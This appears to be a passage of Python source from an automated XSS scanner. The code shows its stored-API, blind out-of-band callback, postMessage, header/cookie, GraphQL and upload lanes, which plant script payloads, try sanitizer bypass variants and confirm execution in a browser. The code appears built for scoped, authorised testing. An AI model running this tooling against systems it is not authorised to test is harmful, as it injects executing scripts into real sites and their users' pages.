                    "score": correlated["score"],
                    "source": correlated["source"]}
        if api_render:
            return {"url": candidates[0]["url"] if candidates
                    else api_render,
                    "via": "api-readback",
                    "interaction": {"search": False, "clicks": 0,
                                    "network_correlated": False,
                                    "api_paths": []},
                    "detail_template": None, "score": 0,
                    "source": "api-readback"}
        return None

    def _api_confirm_render(self, render: dict[str, Any],
                            endpoint: ApiEndpoint, nonce: str,
                            plant_id: Any = None,
                            search_term: str | None = None
                            ) -> dict[str, Any]:
        """Confirm one plant on its render route as viewer B.

        Detail URLs are rebuilt with this plant's own id, the
        recorded search/pagination plan is replayed, and known API
        reads are cache-refreshed so a stale HTTP cache entry cannot
        hide the payload plant.
        """
        url = render["url"]
        template = render.get("detail_template")
        if template and plant_id is not None:
            url = template.replace(
                "{plant_id}", quote(str(plant_id), safe=""))
        self._browser_set_identity(self.viewer, url)
        browser = self._dom_browser_or_none()
        render_confirm = getattr(browser, "render_confirm", None) \
            if browser else None
        interaction = dict(render.get("interaction") or {})
        if interaction.get("clicks"):
            # The payload plant sits after the marker plant in an
            # append-ordered list or carousel, so replay may need a
            # few clicks past the marker position. Still capped.
            interaction["clicks"] = min(
                self.config.max_api_render_interactions,
                int(interaction["clicks"]) + 3)
        if render_confirm is not None and self.config.browser:
            self._bump("browser_confirms")
            self._bump("browser_navigations")
            return render_confirm(
                url, nonce, wait_ms=self.config.dom_wait_ms,
                interaction=interaction,
                search_term=search_term or nonce,
                api_urls=self._api_read_urls(endpoint, plant_id))
        return self._confirm_render(
            url, nonce,
            advance_clicks=int(interaction.get("clicks") or 0))

    def _cleanup_api_plants(self, endpoint: ApiEndpoint, field: str,
                            marker: str) -> str:
        mine = [p for p in self.plants
                if p.get("api") and p["field"] == field
                and p["endpoint"] == endpoint.url(self._api_base())
                and p["cleanup_status"] == "pending"]
        if not mine:
            return "cleaned"
        base = self._api_base()
        collection = re.sub(r"/\{[^}]+\}$", "", endpoint.path)
        attempted = False
        for plant in mine:
            plant_id = plant.get("plant_id")
            if plant_id is None:
                continue
            status, _parsed, _body = self._api_json(
                "DELETE", urljoin(base, f"{collection}/{plant_id}"),
                identity=self.planter)
            if status in (200, 202, 204):
                attempted = True
        status_text = "no_delete_path" if not attempted else "not_cleaned"
        verify_status, _parsed, body = self._api_json(
            "GET", urljoin(base, collection), identity=self.viewer)
        tokens = [str(p["token"]) for p in mine if p.get("token")]
        if verify_status == 200 and body and \
                not any(token in body for token in tokens):
            status_text = "cleaned" if attempted else "not_present"
        for plant in mine:
            plant["cleanup_status"] = status_text
        return status_text

    def test_api_point(self, endpoint: ApiEndpoint,
                       field: str) -> dict[str, Any] | None:
        marker = "lasrapi" + secrets.token_hex(4)
        planted = self._api_plant(
            endpoint, field, marker + PROBE_CHARS + marker, "marker")
        if planted is None:
            return None
        status, _parsed = planted
        if status not in (200, 201, 202):
            self._cleanup_api_plants(endpoint, field, marker)
            return None
        marker_plant_id = self.plants[-1].get("plant_id") \
            if self.plants else None
        render = self._api_find_render(
            endpoint, marker, field=field, plant_id=marker_plant_id)
        if render is None:
            self._cleanup_api_plants(endpoint, field, marker)
            return None
        render_url = render["url"]
        render_via = render["via"]
        self._bump("stored_rendered")
        self._bump("api_rendered")
        for plant in self.plants:
            if plant.get("api") and plant["field"] == field and \
                    plant["endpoint"] == endpoint.url(self._api_base()):
                plant["render_url"] = render_url
        finding: dict[str, Any] = {
            "type": "stored-api",
            "url": endpoint.url(self._api_base()),
            "method": endpoint.method, "source": endpoint.source,
            "render_url": render_url, "render_via": render_via,
            "render_source": render.get("source"),
            "render_score": render.get("score"),
            "render_interaction": render.get("interaction"),
            "parameter": field, "location": "stored-api",
            "contexts": ["dom"], "chars": {}, "occurrences": 1,
            "status": "reflected", "payload": None,
            "payload_name": None, "nonce": None, "signals": None,
            "screenshot": None, "negative_control": None,
            "planter_identity": self._identity_label(self.planter),
            "viewer_identity": self._identity_label(self.viewer),
            "marker": marker,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        # Ladder only when a render candidate is proven: marker in
        # B's DOM (direct, search, pagination, detail, server page),
        # a route whose API response carries the marker, or an
        # operator-named route. Raw JSON read-back alone is storage
        # proof, not a render sink, and planting payloads there only
        # pollutes the target.
        finding["tier1_attempts"] = 0
        finding["bypass_attempts"] = 0
        if self.config.browser and (render_via != "api-readback"
                                    or endpoint.render_routes):
            nonce = "lasr" + secrets.token_hex(6)
            entries = [{"name": e["name"], "payload": e["payload"],
                        "nonce": nonce, "tier": 1, "technique": None}
                       for e in dom_payloads(nonce)
                       [:self.config.max_payloads_per_point]]
            executed_entry = None
            index = 0
            while index < len(entries):
                entry = entries[index]
                index += 1
                if entry["tier"] == 1:
                    finding["tier1_attempts"] += 1
                else:
                    finding["bypass_attempts"] += 1
                    self._bump("bypass_attempts")
                planted = self._api_plant(endpoint, field,
                                          str(entry["payload"] or ""),
                                          "payload")
                if planted is None:
                    break
                self.plants[-1]["token"] = entry["nonce"]
                self.plants[-1]["nonce"] = entry["nonce"]
                payload_plant_id = self.plants[-1].get("plant_id")
                self.plants[-1]["render_url"] = render_url
                if entry["tier"] == 2:
                    self.plants[-1]["bypass_technique"] = \
                        entry["technique"]
                verdict = self._api_confirm_render(
                    render, endpoint, str(entry["nonce"] or ""),
                    plant_id=payload_plant_id,
                    search_term=str(entry["nonce"] or ""))
                if verdict.get("executed"):
                    executed_entry = (entry, verdict)
                    break
                if index == len(entries) and entry["tier"] == 1:
                    # Profile the sanitizer from the API read-back
                    # as viewer: what survived storage is exactly
                    # what the render sink will receive.
                    base = self._api_base()
                    collection = re.sub(r"/\{[^}]+\}$", "",
                                        endpoint.path)
                    _status, _parsed, read_body = self._api_json(
                        "GET", urljoin(base, collection),
                        identity=self.viewer)
                    observations = [{
                        "payload": " ".join(
                            str(e["payload"] or "") for e in entries),
                        "status": _status, "body": read_body,
                        # Marker text survives sanitizers that strip
                        # payload tags (and their nonce) entirely.
                        "nonce": marker}]
                    for variant in self._bypass_variants(
                            finding, "dom", observations, 200):
                        entries.append({**variant, "tier": 2})
            if executed_entry is not None:
                entry, verdict = executed_entry
                benign = "lasrbenign" + secrets.token_hex(4)
                self._api_plant(endpoint, field, benign,
                                "negative-control")
                control_plant_id = None
                if self.plants and self.plants[-1]["kind"] == \
                        "negative-control":
                    self.plants[-1]["render_url"] = render_url
                    control_plant_id = self.plants[-1].get("plant_id")
                control_nonce = "lasr" + secrets.token_hex(6)
                # Same route, same interaction plan, benign plant:
                # search looks for the benign token so the control
                # entry is the one rendered.
                control = self._api_confirm_render(
                    render, endpoint, control_nonce,
                    plant_id=control_plant_id, search_term=benign)
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": "dom",
                    "probe_url": render_url, "nonce": entry["nonce"],
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": entry["tier"],
                    "bypass_technique": entry.get("technique"),
                })
                if entry["tier"] == 2 and \
                        finding["status"] == "confirmed":
                    self._bump("bypass_confirmed")
            elif "filter_profile" not in finding:
                self._bypass_variants(finding, "dom", [], 200)
        finding["cleanup_status"] = self._cleanup_api_plants(
            endpoint, field, marker)
        if finding["status"] == "confirmed":
            self._bump("stored_confirmed")
            self._bump("api_confirmed")
        return finding

    # -- Phase 6: blind XSS ---------------------------------------------
    def _blind_base(self) -> str:
        if self._oob_listener is not None:
            return self._oob_listener.base_url
        return self.config.oob_url.rstrip("/")

    def _blind_state_path(self) -> Path:
        return self.config.out_dir / "blind-state.jsonl"

    def _record_blind_plant(self, nonce: str, endpoint: str,
                            field: str, kind: str,
                            payload_name: str) -> dict[str, Any]:
        plant = {
            "nonce": nonce, "endpoint": endpoint, "field": field,
            "kind": kind, "payload_name": payload_name,
            "oob_path": f"/{nonce}",
            "planted_at": datetime.now(timezone.utc).isoformat(),
            "callback": None, "status": "pending",
        }
        self.blind_plants.append(plant)
        self._bump("blind_plants")
        try:
            path = self._blind_state_path()
            path.parent.mkdir(parents=True, exist_ok=True)
            with path.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps({**plant, "kind": "plant",
                                     "surface": plant["kind"]}) + "\n")
        except OSError:
            pass
        return plant

    def run_blind_lane(self, post_points: list) -> list[dict[str, Any]]:
        """Plant callback payloads, wait, correlate nonce callbacks.

        Plant surfaces: POST form fields (stored-like), API content
        endpoints when the API lane discovered them, and reflected
        query points. Confirmation is the nonce callback itself;
        a benign control plant must not call back.
        """
        config = self.config
        if config.oob_listen:
            self._oob_listener = OobListener(
                config.oob_listen, self._blind_state_path())
            self._oob_listener.start()
        base = self._blind_base()
        planted = 0
        control_nonce = "lasrblindctl" + secrets.token_hex(4)
        surfaces: list[tuple[str, str, str, Any]] = []
        for form_obj, field_name in post_points:
            surfaces.append(("form", form_obj.action, field_name,
                             form_obj))
        for endpoint in self._api_endpoints:
            if endpoint.kind == "content":
                for field_name in api_fields_for(endpoint)[:2]:
                    surfaces.append(("api", endpoint.url(self._api_base()),
                                     field_name, endpoint))
        for point in list(self._points.values()):
            if point.location in ("query", "form", "hidden"):
                surfaces.append(("query", point.template, point.param,
                                 point))
        seen_surfaces: set[tuple[str, str, str]] = set()
        for kind, endpoint_url, field_name, obj in surfaces:
            if planted >= config.max_blind_plants:
                break
            key = (kind, endpoint_url, field_name)
            if key in seen_surfaces:
                continue
            seen_surfaces.add(key)
            nonce = "lasrblind" + secrets.token_hex(6)
            entry = blind_payloads(base, nonce)[1]  # img onerror
            value = entry["payload"]
            ok = False
            try:
                if kind == "form":
                    result = self.fetcher.post(
                        obj.action, obj.build_fields(field_name, value),
                        identity=self.planter)
                    ok = result.status < 500
                    self.plants.append({
                        "kind": "blind", "token": nonce,
                        "endpoint": obj.action,
                        "page_url": obj.page_url, "field": field_name,
                        "status_code": result.status,
                        "planter_identity":
                            self._identity_label(self.planter),
                        "render_url": None,
                        "cleanup_status": "pending",
                        "timestamp": datetime.now(
                            timezone.utc).isoformat()})
                elif kind == "api":
                    payload = self._api_payload(obj, field_name, value,
                                                self.planter)
                    status, parsed, _body = self._api_json(
                        obj.method, endpoint_url, payload,
                        identity=self.planter)
                    ok = 0 < status < 500
                    self.plants.append({
                        "kind": "blind", "token": nonce,
                        "endpoint": endpoint_url, "page_url": None,
                        "field": field_name, "status_code": status,
                        "planter_identity":
                            self._identity_label(self.planter),
                        "render_url": None,
                        "cleanup_status": "pending", "api": True,
                        "method": obj.method,
                        "plant_id": _find_id(parsed),
                        "timestamp": datetime.now(
                            timezone.utc).isoformat()})
                else:
                    result = self.fetcher.fetch(obj.build_url(value))
                    ok = result.status < 500
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                break
            except FetchError:
                self.stats["fetch_errors"] += 1
                continue
            if not ok:
                continue
            planted += 1
            self._record_blind_plant(nonce, endpoint_url, field_name,
                                     kind, entry["name"])
        # Benign control plant on the first form surface: plain text
        # carrying the control nonce must never call back.
        if post_points and planted < config.max_blind_plants:
            form_obj, field_name = post_points[0]
            try:
                self.fetcher.post(
                    form_obj.action,
                    form_obj.build_fields(
                        field_name, f"lasr benign {control_nonce}"),
                    identity=self.planter)
                self._record_blind_plant(control_nonce, form_obj.action,
                                         field_name, "control",
                                         "benign-control")
            except (BudgetExhausted, FetchError):
                pass
        # Correlation window. Local listener matches in memory;
        # external --oob-url polls the operator JSON callback log
        # (xss_oob) for the same window. Poll failures leave plants
        # pending with the error recorded, never a false confirm.
        polled: dict[str, dict[str, Any]] = {}
        if self._oob_listener is None and config.oob_url:
            poll_client = OobPollClient(OobPollConfig.from_env(
                oob_url=config.oob_url,
                poll_url=config.oob_poll_url,
                interval=config.oob_poll_interval,
                timeout=config.timeout))
            poll_result = poll_client.poll(
                [p["nonce"] for p in self.blind_plants],
                wait_seconds=config.blind_wait)
            polled = poll_result.matched
            self.stats["blind_poll_polls"] = poll_result.polls
            self._blind_poll_error = poll_result.error
            for nonce, callback in polled.items():
                try:
                    path = self._blind_state_path()
                    path.parent.mkdir(parents=True, exist_ok=True)
                    with path.open("a", encoding="utf-8") as fh:
                        fh.write(json.dumps(
                            {"kind": "callback", **callback}) + "\n")
                except OSError:
                    pass
        else:
            deadline = time.monotonic() + config.blind_wait
            while time.monotonic() < deadline:
                if self._oob_listener is not None and all(
                        self._oob_listener.matched(p["nonce"])
                        for p in self.blind_plants
                        if p["kind"] != "control"):
                    break
                time.sleep(0.25)
        findings: list[dict[str, Any]] = []
        control_callback = None
        if self._oob_listener is not None:
            control_callback = self._oob_listener.matched(control_nonce)
        else:
            control_callback = polled.get(control_nonce)
        for plant in self.blind_plants:
            plant_cb: dict[str, Any] | None = None
            if self._oob_listener is not None:
                plant_cb = self._oob_listener.matched(plant["nonce"])
            else:
                plant_cb = polled.get(plant["nonce"])
            plant["callback"] = plant_cb
            if plant["kind"] == "control":
                plant["status"] = "control-callback" if plant_cb \
                    else "control-clean"
                continue
            if plant_cb:
                plant["status"] = "confirmed"
                self._bump("blind_callbacks")
                self._bump("blind_confirmed")
                findings.append({
                    "type": "blind", "url": plant["endpoint"],
                    "parameter": plant["field"],
                    "location": f"blind-{plant['kind']}",
                    "contexts": ["blind"], "chars": {},
                    "occurrences": 1,
                    "status": "suspect" if control_callback
                              else "confirmed",
                    "payload": blind_payloads(
                        base, plant["nonce"])[1]["payload"],
                    "payload_name": plant["payload_name"],
                    "nonce": plant["nonce"],
                    "signals": {"oob_callback": True},
                    "callback": plant_cb,
                    "screenshot": None, "evidence_sha256": None,
                    "negative_control": {
                        "executed": bool(control_callback),
                        "nonce": control_nonce},
                    "timestamp": datetime.now(
                        timezone.utc).isoformat(),
                })
            else:
                plant["status"] = "pending"
                self._bump("blind_pending")
        if self._oob_listener is not None:
            self._oob_listener.stop()
            self._oob_listener = None
        return findings

    # -- Phase 7: postMessage DOM ---------------------------------------
    def run_postmessage_lane(self) -> list[dict[str, Any]]:
        """Null-origin harness postMessage probes per route/page."""
        confirmer = self._confirmer_or_none()
        probe_fn = getattr(confirmer, "postmessage_probe", None) \
            if confirmer else None
        if probe_fn is None:
            return []
        targets: list[str] = []
        for seed in self.config.seeds:
            if seed not in targets:
                targets.append(seed)
        base = self.config.seeds[0] if self.config.seeds else ""
        for route in self._spa_routes:
            url = urljoin(base, "/#/" + route.strip("/"))
            if url not in targets:
                targets.append(url)
        for url in self._crawled_urls:
            if url not in targets:
                targets.append(url)
        targets = targets[:self.config.max_postmessage_points]
        # Skip plain pages with no message listener in their HTML
        # when bundle mining also found none: each shape costs a
        # browser navigation. SPA fragment routes always probed.
        if not self._bundle_message_info.get("listeners"):
            filtered: list[str] = []
            for target in targets:
                if "#/" in target:
                    filtered.append(target)
                    continue
                try:
                    page = self.fetcher.fetch(target)
                except (BudgetExhausted, FetchError):
                    continue
                if _MESSAGE_LISTENER_RE.search(page.body):
                    filtered.append(target)
                else:
                    self._bump("postmessage_skipped_no_listener")
            targets = filtered
        self.stats["postmessage_points"] = len(targets)
        findings: list[dict[str, Any]] = []
        for target in targets:
            confirmed = None
            for shape in postmessage_shapes("lasrpmplaceholder"):
                nonce = "lasr" + secrets.token_hex(6)
                message = json.loads(json.dumps(shape["message"])
                                     .replace("lasrpmplaceholder", nonce)) \
                    if not isinstance(shape["message"], str) else \
                    shape["message"].replace("lasrpmplaceholder", nonce)
                # Rebuild with the real nonce embedded in canary JS.
                real = [s for s in postmessage_shapes(nonce)
                        if s["shape"] == shape["shape"]][0]
                message = real["message"]
                self._bump("browser_confirms")
                self._bump("browser_navigations")
                verdict = probe_fn(target, message, nonce)
                if not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                self._bump("browser_confirms")
                control = probe_fn(target, "lasr benign message",
                                   control_nonce)
                confirmed = {
                    "type": "postmessage", "url": target,
                    "parameter": shape["shape"],
                    "location": "postmessage",
                    "contexts": ["dom"], "chars": {},
                    "occurrences": 1,
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload": json.dumps(message)[:500],
                    "payload_name": shape["shape"],
                    "nonce": nonce, "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "origin_check_observed":
                        self._bundle_message_info.get("origin_check"),
                    "message_listeners_mined":
                        self._bundle_message_info.get("listeners"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "timestamp": datetime.now(
                        timezone.utc).isoformat(),
                }
                break
            if confirmed:
                if confirmed["status"] == "confirmed":
                    self._bump("postmessage_confirmed")
                findings.append(confirmed)
        return findings

    # -- Phase 8: header/cookie injection -------------------------------
    def _header_probe_value(self, url: str, header: str,
                            value: str) -> FetchResult | None:
        try:
            if header.startswith("Cookie:"):
                name = header.split(":", 1)[1]
                return self.fetcher.fetch(
                    url, extra_cookies={name: value})
            return self.fetcher.fetch(
                url, extra_headers={header: value})
        except BudgetExhausted:
            self.stats["budget_exhausted"] = True
            return None
        except FetchError:
            self.stats["fetch_errors"] += 1
            return None

    def run_header_lane(self) -> list[dict[str, Any]]:
        """Marker reflection via headers/cookies, ladder, stored log.

        Session-like cookie names are never probed, and identity
        cookies are never overwritten: probe cookies use their own
        names. Identification header stays on every request.
        """
        confirmer = self._confirmer_or_none()
        header_probe = getattr(confirmer, "header_probe", None) \
            if confirmer else None
        pages: list[str] = []
        for url in [*self.config.seeds, *self._crawled_urls]:
            normalized = normalize_url(url) or url
            if normalized not in pages:
                pages.append(normalized)
        pages = pages[:6]
        cookie_names = [n for n in sorted(self._cookie_names_seen)
                        if not _session_like_cookie(n)][:4]
        for name in COOKIE_PROBE_NAMES:
            if name not in cookie_names:
                cookie_names.append(name)
        points: list[tuple[str, str]] = []
        for page in pages:
            for header in HEADER_POINTS:
                points.append((page, header))
            for name in cookie_names[:4]:
                points.append((page, f"Cookie:{name}"))
        points = points[:self.config.max_header_points]
        self.stats["header_points"] = len(points)
        findings: list[dict[str, Any]] = []
        for page, header in points:
            if self.stats["budget_exhausted"]:
                break
            marker = "lasrhdr" + secrets.token_hex(4)
            result = self._header_probe_value(
                page, header, marker + PROBE_CHARS + marker)
            if result is None:
                continue
            analysis = analyze_reflection(result.body, marker)
            stored_render: str | None = None
            stored_body = ""
            if not analysis["reflected"]:
                # Stored variant: header value logged and rendered
                # later (admin log page). Revisit crawled pages
                # without the injected header.
                for candidate in pages:
                    try:
                        revisit = self.fetcher.fetch(candidate)
                    except (BudgetExhausted, FetchError):
                        continue
                    if marker in revisit.body:
                        stored_render = revisit.final_url
                        stored_body = revisit.body
                        break
                if stored_render is None:
                    continue
                analysis = analyze_reflection(stored_body, marker)
            context = (analysis["contexts"] or ["html"])[0]
            finding: dict[str, Any] = {
                "type": "header-stored" if stored_render else "header",
                "url": page, "parameter": header,
                "location": "header", "contexts": analysis["contexts"],
                "chars": analysis["chars"],
                "occurrences": analysis["occurrences"],
                "status": "reflected", "payload": None,
                "payload_name": None, "nonce": None, "signals": None,
                "screenshot": None, "negative_control": None,
                "render_url": stored_render,
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
            observations: list[dict[str, Any]] = []
            attempts = 0
            ladder = []
            for entry in payloads_for_context(
                    context, "lasrnonceplaceholder"):
                nonce = "lasr" + secrets.token_hex(6)
                ladder.append({
                    "name": entry["name"], "nonce": nonce,
                    "payload": entry["payload"].replace(
                        "lasrnonceplaceholder", nonce)})
            for entry in ladder[:self.config.max_payloads_per_point]:
                attempts += 1
                nonce = entry["nonce"]
                payload = entry["payload"]
                # Header values cannot carry raw newlines.
                payload = payload.replace("\r", " ").replace("\n", " ")
                probe = self._header_probe_value(page, header, payload)
                if probe is None:
                    break
                observations.append({
                    "payload": payload, "status": probe.status,
                    "body": probe.body, "nonce": nonce})
                if header_probe is None:
                    continue
                if stored_render:
                    # Payload is now planted via header; confirm in
                    # the viewer browser on the render page.
                    verdict = self._confirm(
                        stored_render, nonce, reset_url=stored_render)
                else:
                    if nonce not in probe.body:
                        continue
                    headers = ({ "Cookie": f"{header.split(':',1)[1]}="
                                 f"{payload}"}
                               if header.startswith("Cookie:")
                               else {header: payload})
                    self._bump("browser_confirms")
                    self._bump("browser_navigations")
                    verdict = header_probe(page, headers, nonce)
                if not verdict.get("executed"):
                    continue
                control_nonce = "lasr" + secrets.token_hex(6)
                if stored_render:
                    control = self._confirm(
                        stored_render, control_nonce,
                        reset_url=stored_render)
                else:
                    headers = ({"Cookie": f"{header.split(':',1)[1]}="
                                "lasrbenign123"}
                               if header.startswith("Cookie:")
                               else {header: "lasrbenign123"})
                    self._bump("browser_confirms")
                    control = header_probe(page, headers, control_nonce)
                finding.update({
                    "payload": payload, "payload_name": entry["name"],
                    "context": context, "nonce": nonce,
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": 1,
                })
                break
            finding["tier1_attempts"] = attempts
            finding["bypass_attempts"] = 0
            if finding["status"] == "confirmed":
                self._bump("header_confirmed")
                if stored_render:
                    self._bump("header_stored_confirmed")
            else:
                self._bypass_variants(finding, context, observations,
                                      result.status)
            findings.append(finding)
        return findings

    def run_api_lane(self) -> list[dict[str, Any]]:
        """Discovery, optional registration, plant/render/confirm."""
        endpoints = self._discover_api_endpoints()
        if self.config.register:
            self._register_accounts(endpoints)
        content = [e for e in endpoints if e.kind == "content"]

        def priority(endpoint: ApiEndpoint) -> tuple[int, str]:
            words = _api_path_words(endpoint.path)
            for rank, hint in enumerate(
                    ("feedback", "review", "comment", "complaint",
                     "message", "profile", "post", "note")):
                if hint in words:
                    return rank, endpoint.path
            return 99, endpoint.path

        content.sort(key=priority)
        findings: list[dict[str, Any]] = []
        for endpoint in content[:self.config.max_api_endpoints]:
            if self.stats["budget_exhausted"]:
                break
            for field_name in api_fields_for(endpoint)[:2]:
                if self._stored_plant_count() >= \
                        self.config.max_stored_plants:
                    break
                finding = self.test_api_point(endpoint, field_name)
                if finding is None:
                    continue
                findings.append(finding)
                if finding["status"] == "confirmed":
                    break  # one confirmed field per endpoint is enough
        # Any API plant not covered by a finding still gets a cleanup
        # attempt and a reported status.
        for endpoint in content:
            for field_name in api_fields_for(endpoint)[:2]:
                if any(p.get("api") and p["field"] == field_name
                       and p["endpoint"] ==
                       endpoint.url(self._api_base())
                       and p["cleanup_status"] == "pending"
                       for p in self.plants):
                    self._cleanup_api_plants(endpoint, field_name, "")
        return findings


    def _emit(self, event: dict[str, Any]) -> None:
        cb = getattr(self.config, "progress_callback", None)
        if cb is not None:
            try:
                cb(event)
            except Exception:
                pass

    def run_graphql_lane(self) -> list[dict[str, Any]]:
        render_urls = list(dict.fromkeys(
            list(self.config.seeds) + self._crawled_urls[:20]))
        lane = GraphQLXssLane(
            GraphQLLaneConfig(
                seeds=self.config.seeds,
                api_paths=sorted(self._api_paths_discovered),
                config_endpoints=list(self.config.graphql_endpoints),
                config_mutations=self._api_config_data.get(
                    "graphql_mutations") or (),
                extra_variables=self._api_config_data.get(
                    "graphql_extra_variables") or {},
                render_urls=render_urls,
                max_mutations=self.config.max_graphql_mutations,
                max_plants=self.config.max_stored_plants,
                max_payloads_per_point=self.config
                .max_payloads_per_point,
                max_bypass_attempts=self.config.max_bypass_attempts
                if self.config.bypass else 0,
                browser=self.config.browser,
                dom_wait_ms=self.config.dom_wait_ms),
            fetcher=self.fetcher,
            confirm_render=lambda url, nonce:
                self._confirm_render(url, nonce),
            payloads_fn=dom_payloads,
            bypass_fn=lambda finding, observations:
                self._bypass_variants(finding, "html", observations),
            plant_registry=self.plants.append,
            can_plant=lambda: self._stored_plant_count()
                < self.config.max_stored_plants,
            planter=self.planter, viewer=self.viewer)
        findings = lane.run()
        self._graphql_discovery = lane.discovery
        for key, value in lane.stats.items():
            if isinstance(value, (int, float)) and not isinstance(
                    value, bool):
                self.stats[key] = value
        if lane.stats.get("budget_exhausted"):
            self.stats["budget_exhausted"] = True
        # Subscription + upload-mutation extension lane, same opt-in.
        for endpoint in (lane.discovery.get("graphql_endpoints") or [])[:2]:
            url = endpoint.get("url") if isinstance(endpoint, dict) else ""
            if not url:
                continue
            ext = GraphQLExtLane(
                GraphQLExtConfig(
                    endpoint=url, render_urls=tuple(render_urls),
                    assisted_subscriptions=tuple(
                        self._api_config_data.get(
                            "graphql_subscriptions") or ()),
                    assisted_uploads=tuple(
                        self._api_config_data.get(
                            "graphql_uploads") or ()),
                    extra_variables=self._api_config_data.get(
                        "graphql_extra_variables") or {},
                    max_plants=self.config.max_stored_plants,
                    scope=self.scope,
                    network_guard=getattr(self.fetcher, "network_guard", None),
                    planter=self.planter, viewer=self.viewer),
                post_json=lambda u, payload, identity:
                    self.fetcher.request_json(
                        "POST", u, payload, identity=identity),
                post_multipart=lambda u, body, ctype, identity:
                    self.fetcher.post_multipart(
                        u, body, ctype, identity=identity),
                fetch_page=lambda u, identity:
                    self.fetcher.fetch(u, identity=identity),
                confirm=lambda u, nonce: self._confirm_render(u, nonce),
                register_plant=self.plants.append,
                can_plant=lambda: self._stored_plant_count()
                    < self.config.max_stored_plants)
            # Re-introspect for schema-driven subscription/upload specs.
            schema_payload = None
            try:
                from .xss_graphql import _INTROSPECTION_QUERY
                resp = self.fetcher.request_json(
                    "POST", url,
                    {"query": _INTROSPECTION_QUERY,
                     "operationName": "IntrospectionQuery"},
                    identity=self.planter)
                if resp.status == 200 and resp.body:
                    parsed_schema = json.loads(resp.body)
                    if isinstance(parsed_schema, dict):
                        schema_payload = parsed_schema
            except Exception:
                schema_payload = None
            findings.extend(ext.run(schema_payload))
            for key, value in ext.stats.items():
                if isinstance(value, (int, float)) and not isinstance(
                        value, bool):
                    self.stats[key] = self.stats.get(key, 0) + value
        return findings

    def run_upload_lane(self) -> list[dict[str, Any]]:
        self.stats["upload_forms"] = len(self._upload_forms)

        def confirm(url: str, nonce: str,
                    requires_click: bool = False) -> dict[str, Any]:
            return self._confirm_render(
                url, nonce,
                advance_clicks=30 if requires_click else 0)

        lane = UploadXssLane(
            post_multipart=lambda url, body, ctype, identity:
                self.fetcher.post_multipart(url, body, ctype,
                                            identity=identity),
            fetch_page=lambda url, identity:
                self.fetcher.fetch(url, identity=identity),
            confirm=confirm,
            register_plant=self.plants.append,
            prepare_viewer=lambda url:
                self._browser_set_identity(self.viewer, url),
            submit_form=lambda url, fields, identity:
                self.fetcher.post(url, list(fields), identity=identity),
            url_allowed=lambda url: bool(
                urlsplit(url).hostname
                and self.scope.allows(urlsplit(url).hostname)),
            config=UploadLaneConfig(
                planter=self.planter, viewer=self.viewer,
                candidate_pages=tuple(
                    list(self.config.seeds) + self._crawled_urls[:12]),
                max_attempts_per_form=self.config.max_upload_attempts,
                max_plants=self.config.max_upload_plants))
        findings = lane.run(list(self._upload_forms.values()))
        for key, value in lane.stats.items():
            if isinstance(value, (int, float)) and not isinstance(
                    value, bool):
                self.stats[key] = value
        return findings

    def run(self) -> dict[str, Any]:
        started = datetime.now(timezone.utc)
        try:
            self._emit({'kind':'lane','lane':'crawl','state':'running'})
            crawled = self.crawl()
            self._emit({'kind':'lane','lane':'crawl','state':'done'})
            self._emit({'kind':'lane','lane':'reflected','state':'running'})
            dom_points = self.discover_spa()
            self.stats["injection_points"] = len(self._points)
            findings: list[dict[str, Any]] = []
            seen_findings: set[tuple[str, str, str]] = set()
            for point in list(self._points.values()):
                if self.stats["budget_exhausted"]:
                    break
                finding = self.test_point(point)
                if finding is None:
                    continue
                key = (finding["url"], finding["parameter"],
                       finding["location"])
                if key in seen_findings:
                    continue
                seen_findings.add(key)
                findings.append(finding)
            # DOM lane: marker probes and confirmations run in parallel
            # across tabs of the one shared Camoufox. Results are
            # collected in input order (executor.map preserves it), so
            # dedup and report ordering stay deterministic regardless
            # of completion order. Close discovery/Phase-1 tabs first
            # so parallel probes get the full tab cap.
            if dom_points and self._own_confirmer is not None:
                self._own_confirmer.close_tabs()
            self._emit({'kind':'lane','lane':'reflected','state':'done'})
            self._emit({'kind':'lane','lane':'dom','state':'running'})
            dom_started = time.monotonic()
            if self.config.dom_tabs > 1 and len(dom_points) > 1:
                with ThreadPoolExecutor(
                        max_workers=self.config.dom_tabs,
                        thread_name_prefix="lasr-dom") as pool:
                    dom_findings = list(pool.map(
                        self.test_dom_point, dom_points))
            else:
                dom_findings = [self.test_dom_point(point)
                                for point in dom_points]
            self.stats["dom_lane_seconds"] = round(
                time.monotonic() - dom_started, 2)
            self.stats["dom_tabs"] = self.config.dom_tabs
            for finding in dom_findings:
                if finding is None:
                    continue
                key = (finding["url"], finding["parameter"],
                       finding["location"])
                if key in seen_findings:
                    continue
                # Guard-redirected SPA routes can render the same sink
                # under several route names (Juice Shop searchValue via
                # chatbot/last-login-ip/order-completion). One unique
                # sink is one finding; the bundle-associated route is
                # probed first and wins.
                if finding.get("type") == "dom" and \
                        finding["status"] == "confirmed":
                    landing = finding.get("marker_landing") or {}
                    sink = (finding["parameter"], landing.get("tag"),
                            landing.get("id"),
                            finding.get("payload_name"))
                    if any(
                            f.get("type") == "dom"
                            and f["status"] == "confirmed"
                            and (f["parameter"],
                                 (f.get("marker_landing") or {}).get("tag"),
                                 (f.get("marker_landing") or {}).get("id"),
                                 f.get("payload_name")) == sink
                            for f in findings):
                        self._bump("dom_duplicate_sink")
                        continue
                seen_findings.add(key)
                findings.append(finding)
            # Phase 4 API/JSON stored lane, sequential for the same
            # identity-switching reason. Opt-in only.
